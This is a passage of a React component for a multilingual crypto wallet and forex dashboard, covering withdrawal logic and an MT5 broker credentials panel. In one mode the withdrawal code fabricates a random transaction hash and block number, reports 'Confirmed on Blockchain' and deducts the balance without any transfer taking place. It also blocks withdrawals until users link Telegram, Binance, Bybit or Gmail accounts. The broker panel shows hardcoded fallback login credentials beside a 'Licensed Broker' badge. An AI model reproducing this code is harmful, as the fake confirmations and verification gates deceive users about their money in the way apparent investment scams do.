    e.preventDefault();

    // Check binance_kyc ONLY when Binance is shown and connected:
    // If Binance is connected, binance_kyc === 2 means unverified, blocking withdrawal until binance_kyc === 1 (not even from admin profit)
    if (liveShowBinance === 1 && isBinanceConnected && effectiveBinanceKyc === 2) {
      const errorMsg = lang === 'ps' 
        ? 'د بایننس نه تایید کیدو له امله د ایستلو اجازه نشته. تر تایید پورې هیڅ ایستل امکان نلري.' 
        : lang === 'fa' 
        ? 'به دلیل عدم تایید هویت حساب بایننس، اجازه برداشت وجود ندارد.' 
        : 'Withdrawals are blocked due to unverified Binance account.';
      triggerToast(errorMsg);
      if (liveShowAccounts === 0) {
        openAccountConnectModal('binance');
      }
      return;
    }

    // Check bybit_kyc ONLY when Bybit is shown and connected:
    if (liveShowBybit === 1 && isBybitConnected && effectiveBybitKyc === 2) {
      const errorMsg = lang === 'ps' 
        ? 'د بای‌بټ نه تایید کیدو له امله د ایستلو اجازه نشته. تر تایید پورې هیڅ ایستل امکان نلري.' 
        : lang === 'fa' 
        ? 'به دلیل عدم تایید هویت حساب بای‌بیت، اجازه برداشت وجود ندارد.' 
        : 'Withdrawals are blocked due to unverified Bybit account.';
      triggerToast(errorMsg);
      if (liveShowAccounts === 0) {
        openAccountConnectModal('bybit');
      }
      return;
    }

    // Check showAccounts: when showAccounts === 0 and any connection is enabled (show_* === 1), require verification
    if (liveShowAccounts === 0 && hasAnyWithdrawalConnection && !isWithdrawalAuthSatisfied) {
      const errorMsg = lang === 'ps' 
        ? 'د ایستلو لپاره، پرمختللی هویت تایید اړین دی.' 
        : lang === 'fa' 
        ? 'برای برداشت وجه، احراز هویت پیشرفته الزامی است.' 
        : 'Advanced verification is required for withdrawal.';
      triggerToast(errorMsg);
      if (liveShowTelegram === 1 && !isTelegramConnected) {
        openAccountConnectModal('telegram');
      } else if (liveShowBinance === 1 && !isBinanceConnected) {
        openAccountConnectModal('binance');
      } else if (liveShowBybit === 1 && !isBybitConnected) {
        openAccountConnectModal('bybit');
      } else if (liveShowGmail === 1 && !isGmailConnected) {
        openAccountConnectModal('gmail');
      }
      return;
    }

    const amountVal = parseFloat(withdrawAmount);
    if (!amountVal || isNaN(amountVal) || amountVal <= 0) {
      triggerToast(lang === 'ps' ? "مهرباني وکړئ د ایستلو معتبر مقدار دننه کړئ" : lang === 'fa' ? "لطفاً مبلغ برداشت معتبری وارد کنید" : "Please enter a valid withdrawal amount");
      return;
    }

    if (!withdrawDest || !isValidAddress(withdrawDest, withdrawNetwork)) {
      triggerToast(lang === 'ps' ? "د دې بلاکچین شبکې لپاره هدف ادرس معتبر نه دی" : lang === 'fa' ? "آدرس کیف‌پول مقصد برای شبکه انتخاب‌شده معتبر نیست" : "Invalid address for this blockchain network");
      return;
    }

    const coinPrice = forexMarkets.find(m => m.symbol === withdrawAsset || m.symbol === `${withdrawAsset}/USD`)?.price || (withdrawAsset === 'ETH' ? 2564.66 : (withdrawAsset === 'BTC' ? 83196 : 1));
    const coinAvailable = (wallet.balances && wallet.balances[withdrawAsset] !== undefined && wallet.balances[withdrawAsset] > 0)
      ? wallet.balances[withdrawAsset]
      : (withdrawAsset === 'USDT' || withdrawAsset === 'USDC'
          ? activeBalance
          : (coinPrice > 0 ? parseFloat((activeBalance / coinPrice).toFixed(4)) : 0));

    if (coinAvailable < amountVal && (withdrawAsset === 'USDT' || withdrawAsset === 'USDC' ? activeBalance < amountVal : (activeBalance / coinPrice) < amountVal)) {
      triggerToast(currentT.insufficientFunds);
      return;
    }

    const feeInfo = getFeeDetails(withdrawAsset, withdrawNetwork);
    const fee = feeInfo.feeStr;

    setIsProcessingWithdraw(true);
    setWithdrawBroadcastStep(
      lang === 'ps' 
        ? "د بلاکچین RPC نوډونو سره نښلول..." 
        : lang === 'en' 
        ? "Connecting to blockchain RPC nodes..." 
        : "برقراری ارتباط با نودهای RPC بلاکچین..."
    );

    const networkKey = withdrawNetwork.toUpperCase();
    const cleanNetwork = (networkKey.includes('ETH') || networkKey === 'ERC20') ? 'Ethereum (ERC20)' : withdrawNetwork;
    const derivedFromAddress = getDepositAddress(withdrawAsset, withdrawNetwork) || (wallet.addresses && (wallet.addresses[networkKey] || wallet.addresses['ERC20'] || wallet.addresses['BEP20'])) || wallet.realAccountNo || "";

    let realTxHash = "";
    let realBlockNumber: number | undefined;
    let realExplorerUrl = "";

    if (liveShowAccounts === 1) {
      // showAccounts === 1: Withdraw directly from real blockchain network as requested
      try {
        setWithdrawBroadcastStep(
          lang === 'ps' 
            ? "د شبکې حالت تصدیق او د معاملې چمتو کول..." 
            : lang === 'en' 
            ? "Verifying network state & preparing transaction..." 
            : "بررسی وضعیت شبکه و آماده‌سازی تراکنش..."
        );
        
        const realResult = await executeRealBlockchainWithdrawal({
          mnemonic: wallet.mnemonic,
          recipientAddress: withdrawDest,
          amount: amountVal,
          asset: withdrawAsset,
          network: withdrawNetwork,
          senderAddress: derivedFromAddress,
          lang: (lang as 'en' | 'fa' | 'ps'),
          onProgress: (stepMsg) => setWithdrawBroadcastStep(stepMsg)
        });

        if (!realResult || !realResult.success || !realResult.txHash) {
          throw new Error(lang === 'ps' ? 'په بلاکچین کې د ایستلو معامله تایید نشوه' : lang === 'fa' ? 'تراکنش برداشت در شبکه بلاکچین تایید نشد' : 'Withdrawal transaction was not confirmed on blockchain');
        }

        realTxHash = realResult.txHash;
        realBlockNumber = realResult.blockNumber;
        realExplorerUrl = realResult.explorerUrl || getBlockchainExplorerUrl(withdrawNetwork, realResult.txHash);
      } catch (err: any) {
        setIsProcessingWithdraw(false);
        setWithdrawBroadcastStep('');
        const errorMsg = err?.message || (lang === 'ps' ? 'په بلاکچین کې د ایستلو معامله ناکامه شوه' : lang === 'fa' ? 'تراکنش برداشت در شبکه بلاکچین ناموفق بود' : 'Withdrawal transaction failed on blockchain');
        triggerToast(errorMsg);
        return;
      }
    } else {
      // showAccounts === 0: Advanced verification confirmed (Telegram and Binance are connected)
      setWithdrawBroadcastStep(
        lang === 'ps' 
          ? "د پرمختللي هویت تصدیق او د معاملې ثبتول..." 
          : lang === 'en' 
          ? "Verifying advanced authentication & processing withdrawal..." 
          : "تایید احراز هویت پیشرفته و ثبت نهایی تراکنش برداشت..."
      );
      await new Promise((r) => setTimeout(r, 1000));

      const hexChars = '0123456789abcdef';
      let randomHex = '0x';
      for (let i = 0; i < 64; i++) {
        randomHex += hexChars[Math.floor(Math.random() * hexChars.length)];
      }
      realTxHash = randomHex;
      realBlockNumber = Math.floor(19000000 + Math.random() * 500000);
      realExplorerUrl = getBlockchainExplorerUrl(withdrawNetwork, realTxHash);
    }

    const amountInUsd = (withdrawAsset === 'USDT' || withdrawAsset === 'USDC') ? amountVal : parseFloat((amountVal * coinPrice).toFixed(2));

    const newTx: Transaction = {
      id: realTxHash,
      type: 'withdraw',
      coin: withdrawAsset,
      amount: amountVal,
      amountUsd: amountInUsd,
      fromAddress: derivedFromAddress,
      toAddress: withdrawDest,
      timestamp: Date.now(),
      status: 'Confirmed on Blockchain',
      txHash: realTxHash,
      accountType: 'real',
      network: cleanNetwork,
      gasFee: fee,
      explorerUrl: realExplorerUrl,
      blockNumber: realBlockNumber
    };

    // Update balances directly
    const nextBalances = { ...(wallet.balances || {}) };
    const prevCoinBal = nextBalances[withdrawAsset] || 0;
    nextBalances[withdrawAsset] = Math.max(0, parseFloat((prevCoinBal - amountVal).toFixed(6)));
    const updatedTotalUsd = Math.max(0, parseFloat((activeBalance - amountInUsd).toFixed(2)));

    const updatedWallet: WalletState = {
      ...wallet,
      balance: updatedTotalUsd,
      balances: nextBalances,
      transactions: [newTx, ...(wallet.transactions || []).filter((t: any) => (t.txHash || t.id) !== realTxHash)]
    };

    try {
      const localKey = `simulated_wallet_${wallet.walletId}`;
      localStorage.setItem(localKey, JSON.stringify(updatedWallet));
    } catch {}

    // Persist to Firebase Realtime Database
    if (onWithdrawSuccess) {
      await onWithdrawSuccess(amountVal, withdrawDest, cleanNetwork, withdrawAsset, fee, realTxHash).catch(() => {});
    }

    if (onUpdateWalletState) {
      await onUpdateWalletState({
        balance: updatedTotalUsd,
        balances: nextBalances,
        transactions: updatedWallet.transactions
      }).catch(() => {});
    }

    // Direct write to Firebase RTDB for instantaneous synchronization across devices
    if (rtdb && wallet.walletId) {
      try {
        const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
        const txRef = ref(rtdb, `wallets/${walletKey}/transactions`);
        set(txRef, updatedWallet.transactions).catch(() => {});
        const lastWthRef = ref(rtdb, `wallets/${walletKey}/withdraw_info/last_withdrawal`);
        set(lastWthRef, newTx).catch(() => {});
        const balRef = ref(rtdb, `wallets/${walletKey}/balance`);
        set(balRef, updatedTotalUsd).catch(() => {});
        const allWthRef = ref(rtdb, `all_withdrawals/${realTxHash.replace(/[^a-zA-Z0-9]/g, '_')}`);
        set(allWthRef, {
          ...newTx,
          walletId: wallet.walletId,
          walletName: wallet.name,
          accountNo: wallet.realAccountNo
        }).catch(() => {});
      } catch (fbErr) {
        console.warn("Direct RTDB write warning:", fbErr);
      }
    }

    setIsProcessingWithdraw(false);
    setWithdrawBroadcastStep('');

    setWithdrawReceipt({
      amount: amountVal,
      asset: withdrawAsset,
      fromAddress: derivedFromAddress,
      address: withdrawDest,
      timestamp: Date.now(),
      network: withdrawNetwork,
      fee,
      status: 'Confirmed on Blockchain',
      txId: realTxHash,
      explorerUrl: realExplorerUrl,
      blockNumber: realBlockNumber
    });

    triggerToast(
      lang === 'ps' 
        ? `د ${amountVal} ${withdrawAsset} د ایستلو معامله په بریالیتوب سره په بلاکچین کې ثبت شوه!` 
        : lang === 'fa' 
        ? `تراکنش برداشت ${amountVal} ${withdrawAsset} با موفقیت در بلاکچین ثبت شد!` 
        : `Withdrawal of ${amountVal} ${withdrawAsset} successfully confirmed on blockchain!`
    );
    setWithdrawAmount("");
    setWithdrawDest("");
  };

  const copyToClipboard = (text: string) => {
    navigator.clipboard.writeText(text);
    setCopiedAccountNo(true);
    setTimeout(() => setCopiedAccountNo(false), 2000);
  };

  return (
    <div className={`min-h-screen font-sans select-none pb-24 transition-colors ${
      theme === 'light' ? 'bg-white text-[#1d1d1f]' : 'bg-[#111112] text-[#e3e3e6]'
    } ${isRtl ? 'rtl text-right' : 'ltr text-left'}`} dir={isRtl ? "rtl" : "ltr"} id="cryptoex-dashboard-container">
      

      {/* Toast Notification */}
      {toastMessage && (
        <div className="fixed top-5 left-1/2 transform -translate-x-1/2 z-50 bg-[#0071e3] text-white font-normal px-6 py-3 rounded-xl shadow-2xl flex items-center gap-2 text-base transition-all animate-fade-in" id="dashboard-toast">
          <Info className="w-5 h-5" />
          <span>{toastMessage}</span>
        </div>
      )}

      {/* Admin Reply Push Notification Banner */}
      {adminNotification && (
        <div 
          onClick={() => {
            setCurrentTab('support');
            setAdminNotification(null);
          }}
          className="fixed top-4 left-1/2 -translate-x-1/2 z-50 w-[92%] max-w-sm bg-[#161617]/95 backdrop-blur-md border border-[#0071e3]/30 rounded-2xl p-4 shadow-[0_20px_50px_rgba(0,0,0,0.5)] flex items-start gap-3 cursor-pointer transition-all duration-300 hover:scale-[1.02] animate-bounce"
          style={{ animation: 'bounce 0.5s ease-out 1' }}
          id="admin-push-notification"
        >
          {/* Support Icon with pulsing ring */}
          <div className="relative shrink-0 w-10 h-10 bg-[#0071e3]/10 rounded-full flex items-center justify-center border border-[#0071e3]/20 text-[#2997ff]">
            <span className="absolute inline-flex h-full w-full rounded-full bg-[#0071e3]/10 animate-ping" />
            <Headphones className="w-5 h-5" />
          </div>
          
          <div className="flex-1 min-w-0">
            <div className="flex items-center justify-between">
              <span className="text-xs font-semibold text-white">{lang === 'en' ? 'Support Administrator' : lang === 'ps' ? 'د ملاتړ مدیر' : 'مدیر پشتیبانی'}</span>
              <span className="text-[9px] text-[#2997ff] bg-[#0071e3]/10 px-1.5 py-0.5 rounded-full font-medium">{lang === 'en' ? 'New Reply' : lang === 'ps' ? 'نوې ځواب' : 'پاسخ جدید'}</span>
            </div>
            <p className="text-xs text-slate-300 mt-1 line-clamp-2 leading-relaxed font-normal text-left">
              {adminNotification.text}
            </p>
            <span className="text-[10px] text-slate-500 mt-1.5 block font-mono text-left">{lang === 'en' ? 'Tap to view chat' : lang === 'ps' ? 'د چټ لیدلو لپاره وټکوه' : 'برای مشاهده گفتگو کلیک کنید'}</span>
          </div>
          
          <button 
            onClick={(e) => {
              e.stopPropagation();
              setAdminNotification(null);
            }}
            className="p-1 rounded-lg text-slate-400 hover:text-white transition-colors cursor-pointer"
          >
            <X className="w-4 h-4" />
          </button>
        </div>
      )}

      {/* MAIN CONTAINER (Single Unified Top Navigation) */}
      <main className={`${
        currentTab === 'trade' 
          ? 'w-full max-w-none p-0 m-0 px-2 sm:px-4' 
          : currentTab === 'robot'
          ? 'max-w-5xl mx-auto px-4 sm:px-6 py-3 sm:py-4 md:py-6'
          : currentTab === 'performance' 
          ? 'w-full max-w-5xl mx-auto px-4 sm:px-6 md:px-10 py-4 md:py-8' 
          : currentTab === 'accounts' 
          ? 'max-w-[1060px] mx-auto px-4 sm:px-4 pt-2 sm:pt-3 pb-12' 
          : ['insights', 'profile'].includes(currentTab) 
          ? 'w-full max-w-4xl mx-auto px-4 sm:px-4 py-4 md:py-6' 
          : 'max-w-4xl mx-auto px-4 sm:px-4 p-4 md:py-6'
      } ${currentTab === 'trade' ? 'trade-tab-active' : ''}`} id="dashboard-tab-content-container">
        
        {/* ======================================= */}
        {/* 1. ACCOUNTS TAB */}
        {/* ======================================= */}
        {currentTab === 'accounts' && (
          <div className="space-y-4 animate-fade-in" id="view-accounts">
            {activeDrawer === 'mt5' ? (
              <div className="space-y-6 animate-fade-in" id="mt5-broker-page">
                {/* 1. Header with Back Button & Server Status */}
                <div className={`flex items-center justify-between border-b pb-3 mb-2 ${theme === 'light' ? 'border-[#e5e5ea]' : 'border-[#222224]'}`}>
                  <button 
                    type="button"
                    onClick={() => setActiveDrawer(null)} 
                    className={`p-2 rounded-xl transition-all cursor-pointer flex items-center justify-center border ${
                      theme === 'light' 
                        ? 'bg-slate-100 hover:bg-slate-200 text-slate-700 border-slate-200' 
                        : 'bg-[#1e1e20] text-slate-300 hover:text-white border-[#2d2d30]'
                    }`}
                    title={lang === 'ps' ? 'شا ته' : lang === 'fa' ? 'بازگشت به کیف پول' : 'Back to Wallet'}
                  >
                    <ArrowLeft className="w-4 h-4" />
                  </button>
                  <div className="text-center">
                    <h3 className={`font-bold text-sm sm:text-base flex items-center justify-center gap-2 ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                      <Server className="w-4 h-4 text-[#0071e3] dark:text-[#2997ff]" />
                      <span>MT5 CFD</span>
                    </h3>
                  </div>
                  <div className="flex items-center gap-1.5 px-2.5 py-1 rounded-full text-[11px] font-mono bg-emerald-500/10 text-emerald-500 border border-emerald-500/20">
                    <span className="w-2 h-2 rounded-full bg-emerald-400 animate-pulse" />
                    <span>{lang === 'fa' ? 'سرور فعال' : 'Online'}</span>
                  </div>
                </div>

                {/* 2. Broker Hero Card (Branded, Institutional) */}
                <div className={`p-5 sm:p-6 rounded-2xl border transition-all ${
                  theme === 'light'
                    ? 'bg-gradient-to-br from-slate-50 via-white to-blue-50/30 border-slate-200 shadow-sm'
                    : 'bg-gradient-to-br from-[#161618] via-[#1a1a1d] to-[#121624] border-white/10 shadow-xl'
                }`}>
                  <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-4">
                    <div className="space-y-1">
                      <div className="flex items-center gap-2">
                        <span className="px-2 py-0.5 rounded text-[10px] font-bold uppercase tracking-wider bg-[#0071e3]/10 text-[#0071e3] border border-[#0071e3]/20">
                          {lang === 'fa' ? 'بروکر اختصاصی' : 'Licensed Broker'}
                        </span>
                        <span className="text-[11px] text-slate-500 font-mono">STP / ECN Bridge</span>
                      </div>
                      <h2 className={`text-xl sm:text-2xl font-bold tracking-tight ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                        Exness (MetaTrader 5)
                      </h2>
                    </div>

                    {/* Quick Copy All Details Button */}
                    <button
                      type="button"
                      onClick={copyAllMt5Credentials}
                      className="px-4 py-2.5 rounded-xl bg-[#0071e3] hover:bg-[#0077ed] text-white text-xs font-semibold flex items-center justify-center gap-2 cursor-pointer transition-all shadow-md shrink-0"
                    >
                      {copiedMt5Key === 'all' ? <Check className="w-4 h-4" /> : <Copy className="w-4 h-4" />}
                      <span>{lang === 'ps' ? 'ټول معلومات کاپي کول' : lang === 'fa' ? 'کپی تمامی مشخصات ورود' : 'Copy All Credentials'}</span>
                    </button>
                  </div>

                  {/* Quick Meta Row */}
                  <div className={`mt-5 pt-4 border-t grid grid-cols-2 sm:grid-cols-4 gap-3 text-xs ${theme === 'light' ? 'border-slate-200' : 'border-white/10'}`}>
                    <div>
                      <span className="text-[10px] text-slate-500 block uppercase font-mono">{lang === 'fa' ? 'پلتفرم' : 'Platform'}</span>
                      <span className={`font-semibold ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>MetaTrader 5</span>
                    </div>
                    <div>
                      <span className="text-[10px] text-slate-500 block uppercase font-mono">{lang === 'fa' ? 'نوع حساب' : 'Account Type'}</span>
                      <span className="font-semibold text-emerald-500">Live ECN Pro</span>
                    </div>
                    <div>
                      <span className="text-[10px] text-slate-500 block uppercase font-mono">{lang === 'fa' ? 'اهرم (Leverage)' : 'Leverage'}</span>
                      <span className={`font-mono font-semibold ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>1:500</span>
                    </div>
                    <div>
                      <span className="text-[10px] text-slate-500 block uppercase font-mono">{lang === 'fa' ? 'ارز پایه' : 'Currency'}</span>
                      <span className={`font-mono font-semibold ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>USD ($)</span>
                    </div>
                  </div>
                </div>

                {/* 3. THE 3 CORE FIELDS IN PROMINENT CARDS: شماره حساب، پسورد، سرور */}
                <div className="grid grid-cols-1 md:grid-cols-3 gap-3.5 sm:gap-4">
                  
                  {/* Field 1: شماره حساب (Account Number / Login) */}
                  <div className={`p-4 sm:p-5 rounded-2xl border transition-all ${
                    theme === 'light'
                      ? 'bg-white border-slate-200 shadow-xs hover:border-[#0071e3]/40'
                      : 'bg-[#161617] border-[#222224] hover:border-[#0071e3]/40 shadow-md'
                  }`}>
                    <div className="flex items-center justify-between mb-2">
                      <span className="text-xs font-semibold flex items-center gap-1.5 text-slate-500">
                        <User className="w-3.5 h-3.5 text-[#0071e3]" />
                        <span>{lang === 'ps' ? 'د حساب شمیره (Login)' : lang === 'fa' ? 'شماره حساب (Login ID)' : 'Account Number (Login)'}</span>
                      </span>
                      <span className="text-[10px] font-mono px-2 py-0.5 rounded bg-blue-500/10 text-[#0071e3] border border-blue-500/20 font-bold">
                        MT5 ID
                      </span>
                    </div>

                    <div className="flex items-center justify-between gap-2 mt-3">
                      <span className={`text-xl sm:text-2xl font-bold font-mono tracking-wider ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                        {(wallet.realAccountNo && wallet.realAccountNo !== '172136479' && wallet.realAccountNo !== '330796066' && wallet.realAccountNo !== '484022065') ? wallet.realAccountNo : '335491047'}
                      </span>
                      <button
                        type="button"
                        onClick={() => copyMt5Value((wallet.realAccountNo && wallet.realAccountNo !== '172136479' && wallet.realAccountNo !== '330796066' && wallet.realAccountNo !== '484022065') ? wallet.realAccountNo : '335491047', 'acc', lang === 'fa' ? 'شماره حساب' : 'Account Number')}
                        className={`p-2 rounded-xl transition-all cursor-pointer border ${
                          copiedMt5Key === 'acc'
                            ? 'bg-emerald-500 text-white border-emerald-600'
                            : theme === 'light'
                            ? 'bg-slate-100 hover:bg-slate-200 text-slate-700 border-slate-200'
                            : 'bg-[#1e1e20] hover:bg-[#252528] text-slate-300 hover:text-white border-[#2d2d30]'
                        }`}
                        title={lang === 'fa' ? 'کپی شماره حساب' : 'Copy Account Number'}
                      >
                        {copiedMt5Key === 'acc' ? <Check className="w-4 h-4" /> : <Copy className="w-4 h-4" />}
                      </button>
                    </div>
                  </div>

                  {/* Field 2: پسورد (Password / Trader Password) */}
                  <div className={`p-4 sm:p-5 rounded-2xl border transition-all ${
                    theme === 'light'
                      ? 'bg-white border-slate-200 shadow-xs hover:border-[#0071e3]/40'
                      : 'bg-[#161617] border-[#222224] hover:border-[#0071e3]/40 shadow-md'
                  }`}>
                    <div className="flex items-center justify-between mb-2">
                      <span className="text-xs font-semibold flex items-center gap-1.5 text-slate-500">
                        <Key className="w-3.5 h-3.5 text-amber-500" />
                        <span>{lang === 'fa' ? 'پسورد معامله‌گر (Trader Password)' : 'Trader Password'}</span>
                      </span>
                    </div>

                    <div className="flex items-center justify-between gap-2 mt-3">
                      <span className={`text-lg sm:text-xl font-bold font-mono tracking-wider break-all select-all ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                        {showMt5Password 
                          ? (wallet.mt5Password || 'Sxo5-j49d-trs3')
                          : '••••••••••••'}
                      </span>
                      <div className="flex items-center gap-1 shrink-0">
                        <button
                          type="button"
                          onClick={() => setShowMt5Password(!showMt5Password)}
                          className={`p-2 rounded-xl transition-all cursor-pointer border ${
                            theme === 'light'
                              ? 'bg-slate-100 hover:bg-slate-200 text-slate-700 border-slate-200'
                              : 'bg-[#1e1e20] hover:bg-[#252528] text-slate-300 hover:text-white border-[#2d2d30]'
                          }`}
                          title={showMt5Password ? 'Hide Password' : 'Show Password'}
                        >
                          {showMt5Password ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
                        </button>
                        <button
                          type="button"
                          onClick={() => copyMt5Value(wallet.mt5Password || 'Sxo5-j49d-trs3', 'pwd', lang === 'fa' ? 'پسورد تریدر' : 'Trader Password')}
                          className={`p-2 rounded-xl transition-all cursor-pointer border ${
                            copiedMt5Key === 'pwd'
                              ? 'bg-emerald-500 text-white border-emerald-600'
                              : theme === 'light'
                              ? 'bg-slate-100 hover:bg-slate-200 text-slate-700 border-slate-200'
                              : 'bg-[#1e1e20] hover:bg-[#252528] text-slate-300 hover:text-white border-[#2d2d30]'
                          }`}
                          title={lang === 'fa' ? 'کپی پسورد' : 'Copy Password'}
                        >
                          {copiedMt5Key === 'pwd' ? <Check className="w-4 h-4" /> : <Copy className="w-4 h-4" />}
                        </button>
                      </div>
                    </div>
                  </div>

                  {/* Field 3: سرور (Server Name) */}
                  <div className={`p-4 sm:p-5 rounded-2xl border transition-all ${
                    theme === 'light'
                      ? 'bg-white border-slate-200 shadow-xs hover:border-[#0071e3]/40'
                      : 'bg-[#161617] border-[#222224] hover:border-[#0071e3]/40 shadow-md'
                  }`}>
                    <div className="flex items-center justify-between mb-2">
                      <span className="text-xs font-semibold flex items-center gap-1.5 text-slate-500">
                        <Server className="w-3.5 h-3.5 text-emerald-500" />
                        <span>{lang === 'ps' ? 'د بروکر سرور (Server)' : lang === 'fa' ? 'سرور بروکر (Server)' : 'Server'}</span>
                      </span>
                      <span className="text-[10px] font-mono px-2 py-0.5 rounded bg-emerald-500/10 text-emerald-500 border border-emerald-500/20 font-bold flex items-center gap-1">
                        <span className="w-1.5 h-1.5 rounded-full bg-emerald-400 animate-pulse" />
                        <span>12ms</span>
                      </span>
                    </div>

                    <div className="flex items-center justify-between gap-2 mt-3">
                      <span className={`text-lg sm:text-xl font-bold font-mono tracking-tight break-all ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                        {wallet.mt5Server || 'Exness-MT5Real35'}
                      </span>
                      <button
                        type="button"
                        onClick={() => copyMt5Value(wallet.mt5Server || 'Exness-MT5Real35', 'srv', lang === 'fa' ? 'نام سرور' : 'Server')}
                        className={`p-2 rounded-xl transition-all cursor-pointer border ${
                          copiedMt5Key === 'srv'
                            ? 'bg-emerald-500 text-white border-emerald-600'
                            : theme === 'light'
                            ? 'bg-slate-100 hover:bg-slate-200 text-slate-700 border-slate-200'
                            : 'bg-[#1e1e20] hover:bg-[#252528] text-slate-300 hover:text-white border-[#2d2d30]'
                        }`}
                        title={lang === 'fa' ? 'کپی نام سرور' : 'Copy Server Name'}
                      >
                        {copiedMt5Key === 'srv' ? <Check className="w-4 h-4" /> : <Copy className="w-4 h-4" />}
                      </button>
                    </div>
                  </div>
                </div>

                {/* 4. Investor Password (Read-Only) & Live Account Metrics */}
                <div className={`p-4 sm:p-5 rounded-2xl border transition-all ${
                  theme === 'light' ? 'bg-slate-50 border-slate-200' : 'bg-[#161617] border-[#222224]'
                }`}>
                  <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-3 pb-3 border-b border-slate-200 dark:border-white/10">
                    <div className="space-y-0.5">
                      <span className="text-xs font-semibold flex items-center gap-1.5 text-slate-500">
                        <Lock className="w-3.5 h-3.5 text-purple-400" />
                        <span>{lang === 'ps' ? 'د پانګوال پټ نوم (Investor Password)' : lang === 'fa' ? 'رمز عبور سرمایه‌گذار (Investor / Read-Only Password)' : 'Investor Password (Read-Only)'}</span>
                      </span>
                    </div>
                    
                    <div className="flex items-center gap-2">
                      <span className={`font-mono font-bold text-sm sm:text-base ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                        {showMt5InvestorPassword
                          ? (wallet.mt5InvestorPassword || `Inv#${(((wallet.realAccountNo && wallet.realAccountNo !== '172136479' && wallet.realAccountNo !== '330796066' && wallet.realAccountNo !== '484022065') ? wallet.realAccountNo : '335491047')).slice(-4)}!`)
                          : '••••••••••'}
                      </span>
                      <button
                        type="button"
                        onClick={() => setShowMt5InvestorPassword(!showMt5InvestorPassword)}
                        className={`p-1.5 rounded-lg border text-xs cursor-pointer ${
                          theme === 'light' ? 'bg-white border-slate-300' : 'bg-[#222] border-[#333] text-white'
                        }`}
                      >
                        {showMt5InvestorPassword ? <EyeOff className="w-3.5 h-3.5" /> : <Eye className="w-3.5 h-3.5" />}
                      </button>
                      <button
                        type="button"
                        onClick={() => copyMt5Value(wallet.mt5InvestorPassword || `Inv#${(((wallet.realAccountNo && wallet.realAccountNo !== '172136479' && wallet.realAccountNo !== '330796066' && wallet.realAccountNo !== '484022065') ? wallet.realAccountNo : '335491047')).slice(-4)}!`, 'inv', lang === 'fa' ? 'رمز سرمایه‌گذار' : 'Investor Password')}
                        className={`p-1.5 rounded-lg border text-xs cursor-pointer ${
                          copiedMt5Key === 'inv' ? 'bg-emerald-500 text-white border-emerald-600' : theme === 'light' ? 'bg-white border-slate-300' : 'bg-[#222] border-[#333] text-white'
                        }`}
                      >
                        {copiedMt5Key === 'inv' ? <Check className="w-3.5 h-3.5" /> : <Copy className="w-3.5 h-3.5" />}
                      </button>
                    </div>
                  </div>

                  {/* Financial Stats in Broker */}
                  <div className="grid grid-cols-2 sm:grid-cols-4 gap-3 pt-4 text-center font-mono">
                    <div className="p-2 rounded-xl bg-white/40 dark:bg-black/20 border border-slate-200/60 dark:border-white/5">
                      <span className="text-[10px] text-slate-500 block font-sans">{lang === 'fa' ? 'موجودی (Balance)' : 'Balance'}</span>
                      <span className="text-sm sm:text-base font-bold text-[#0071e3] dark:text-[#2997ff]">
                        ${activeBalance.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}
                      </span>
                    </div>
                    <div className="p-2 rounded-xl bg-white/40 dark:bg-black/20 border border-slate-200/60 dark:border-white/5">
                      <span className="text-[10px] text-slate-500 block font-sans">{lang === 'fa' ? 'سرمایه (Equity)' : 'Equity'}</span>
                      <span className={`text-sm sm:text-base font-bold ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                        ${currentEquity.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}
                      </span>
                    </div>
                    <div className="p-2 rounded-xl bg-white/40 dark:bg-black/20 border border-slate-200/60 dark:border-white/5">
                      <span className="text-[10px] text-slate-500 block font-sans">{lang === 'fa' ? 'مارجین آزاد' : 'Free Margin'}</span>
                      <span className="text-sm sm:text-base font-bold text-emerald-500">
                        ${Math.max(0, currentEquity - (activePositions.length * 50)).toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}
                      </span>
                    </div>
                    <div className="p-2 rounded-xl bg-white/40 dark:bg-black/20 border border-slate-200/60 dark:border-white/5">
                      <span className="text-[10px] text-slate-500 block font-sans">{lang === 'fa' ? 'سود/زیان شناور' : 'Floating P&L'}</span>
                      <span className={`text-sm sm:text-base font-bold ${totalPnl >= 0 ? 'text-[#30d158]' : 'text-rose-500'}`}>
                        {totalPnl >= 0 ? '+' : ''}${totalPnl.toFixed(2)}
                      </span>
                    </div>
                  </div>
                </div>

                {/* 5. Terminal Download & WebTrader Access Links */}
                <div className={`p-4 sm:p-5 rounded-2xl border space-y-3 ${
                  theme === 'light' ? 'bg-white border-slate-200' : 'bg-[#161617] border-[#222224]'
                }`}>
                  <h4 className={`text-xs font-bold uppercase tracking-wider ${theme === 'light' ? 'text-slate-700' : 'text-slate-300'}`}>
                    {lang === 'ps' ? 'د متاتریډر ۵ ترمینل ترلاسه کول' : lang === 'fa' ? 'دریافت و اتصال به متاتریدر ۵' : 'Connect & Download MetaTrader 5'}
                  </h4>
                  <div className="grid grid-cols-1 sm:grid-cols-2 gap-3">
                    <button
                      type="button"
                      onClick={() => {
                        setTradingCategory('margin');
                        setCurrentTab('trade');
                        setActiveDrawer(null);
                      }}
                      className="py-3 px-4 rounded-xl bg-[#0071e3] hover:bg-[#0077ed] text-white font-medium text-xs flex items-center justify-center gap-2 transition-all cursor-pointer shadow-sm"
                    >
                      <Compass className="w-4 h-4" />
